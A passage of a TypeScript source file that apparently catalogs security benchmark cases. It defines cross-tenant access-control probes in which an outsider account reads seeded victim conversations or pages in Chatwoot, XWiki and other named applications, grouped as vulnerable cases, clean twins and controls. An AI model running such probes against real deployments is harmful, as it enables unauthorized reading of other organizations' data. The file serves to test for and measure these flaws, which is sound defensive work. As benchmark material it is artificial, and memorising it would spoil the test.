// ---------------------------------------------------------------------------------------------

const CHATWOOT_READ: FarmFields = {
  app: 'chatwoot',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  summary: 'Outsider-account administrator reads the seeded account-A conversation',
  endpoints: [
    ['GET', '/api/v1/accounts/:accountId/conversations'],
    ['GET', '/api/v1/accounts/:accountId/conversations/:conversationId'],
  ],
  turns: rt => {
    const account = seedValue(
      rt,
      'private_seed_object.account_id',
      seedValue(rt, 'org_a_owner.account_id', '1'),
    )
    const base = `/api/v1/accounts/${account}/conversations`
    const display = seedOrCapture(rt, 'private_seed_object.display_id', 0, 'data.payload.0.id')
    return ownerBaselineThenOutsider(
      rt,
      { path: base },
      `${base}/${display}`,
      'Outsider-account read of a victim conversation',
    )
  },
}

// ---------------------------------------------------------------------------------------------
// XWiki 15.10.10 / 15.10.11 (wiki space per tenant; REST clients authenticate with the persona's Basic header)
// ---------------------------------------------------------------------------------------------

const XWIKI_READ: FarmFields = {
  app: 'xwiki',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: 'authorization',
  summary: 'Outsider-space owner reads the seeded OrgA canary page over REST',
  endpoints: [
    ['GET', '/xwiki/rest/wikis/xwiki/spaces/:space/pages'],
    ['GET', '/xwiki/rest/wikis/xwiki/spaces/:space/pages/:page'],
  ],
  turns: rt => {
    const space = seedValue(rt, 'private_seed_object.space', 'OrgA')
    const page = seedValue(rt, 'private_seed_object.page', 'Canary')
    const base = `/xwiki/rest/wikis/xwiki/spaces/${space}/pages`
    return ownerBaselineThenOutsider(
      rt,
      { path: base, query: { media: 'json' } },
      `${base}/${page}?media=json`,
      'Outsider-space read of a victim-restricted page',
    )
  },
}

/**
 * The 16-case pilot: Grafana (Mode A + Mode D) / Label Studio / Chatwoot / XWiki vuln + clean-twin pairs, 5
 * single-instance cases (Twenty x2, Formbricks, Documenso x2), and the Directus Mode-D clean-only `0` FP control.
 */
export const PILOT_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  ...twinPair('grafana-teams-members-rbac', GRAFANA_TEAMS_MEMBERS_RBAC),
  ...twinPair('grafana-teams-members-prove', GRAFANA_TEAMS_MEMBERS_PROVE),
  farmCase('twenty-metadata-app-registration-isolation', 'vuln', TWENTY_METADATA_ISOLATION),
  farmCase('twenty-graphql-cross-workspace-read', 'vuln', TWENTY_GRAPHQL_READ),
  farmCase('formbricks-responses-secondary-fk', 'vuln', FORMBRICKS_SECONDARY_FK),
  farmCase('documenso-trpc-folder-read', 'vuln', DOCUMENSO_FOLDER_READ),
  farmCase('documenso-step-up', 'vuln', DOCUMENSO_STEP_UP),
  cleanControl('directus-prove-isolation-clean', DIRECTUS_PROVE),
  ...twinPair('label-studio-cross-org-project-read', LABEL_STUDIO_READ),
  ...twinPair('chatwoot-cross-account-conversation-read', CHATWOOT_READ),
  ...twinPair('xwiki-cross-space-page-read', XWIKI_READ),
])

/** Farm cases outside the pilot (selectable with `--case` / `--app`). */
export const EXTENDED_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  cleanControl('directus-records-clean-control', DIRECTUS_READ),
  farmCase('formbricks-action-classes-cross-org-read', 'vuln', FORMBRICKS_ACTION_CLASSES),
  farmCase('formbricks-webhooks-cross-org-read', 'vuln', FORMBRICKS_WEBHOOKS),
  farmCase('formbricks-baseline-read', 'vuln', FORMBRICKS_BASELINE_READ),
  farmCase('formbricks-server-action', 'vuln', FORMBRICKS_SERVER_ACTION),
  farmCase('documenso-trpc-template-read', 'vuln', DOCUMENSO_TEMPLATE_READ),
  farmCase('twenty-graphql-mass-assign', 'vuln', TWENTY_MASS_ASSIGN),
  farmCase('twenty-field-scope-rls', 'vuln', TWENTY_FIELD_SCOPE),
  farmCase('twenty-rbac', 'vuln', TWENTY_RBAC),
])

export const ALL_UPPER_BOUND_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  ...LOOPBACK_CASES,
  ...PILOT_CASES,
  ...EXTENDED_CASES,
])

export interface UpperBoundCaseFilter {
  readonly caseId?: string
  readonly app?: string
  readonly target: UpperBoundTargetKind
  /** Restrict farm runs to the 16-case pilot (default: pilot + extended). */
  readonly pilotOnly?: boolean
}

/** Cases for one runner invocation (`--case` / `--app` narrow the target kind's catalog). */
export function selectUpperBoundCases(filter: UpperBoundCaseFilter): UpperBoundCaseSpec[] {
  const farm = filter.pilotOnly ? PILOT_CASES : [...PILOT_CASES, ...EXTENDED_CASES]
  const pool = filter.target === 'loopback' ? LOOPBACK_CASES : farm
  return pool.filter(
    c => (!filter.caseId || c.id === filter.caseId) && (!filter.app || c.app === filter.app),
  )
}
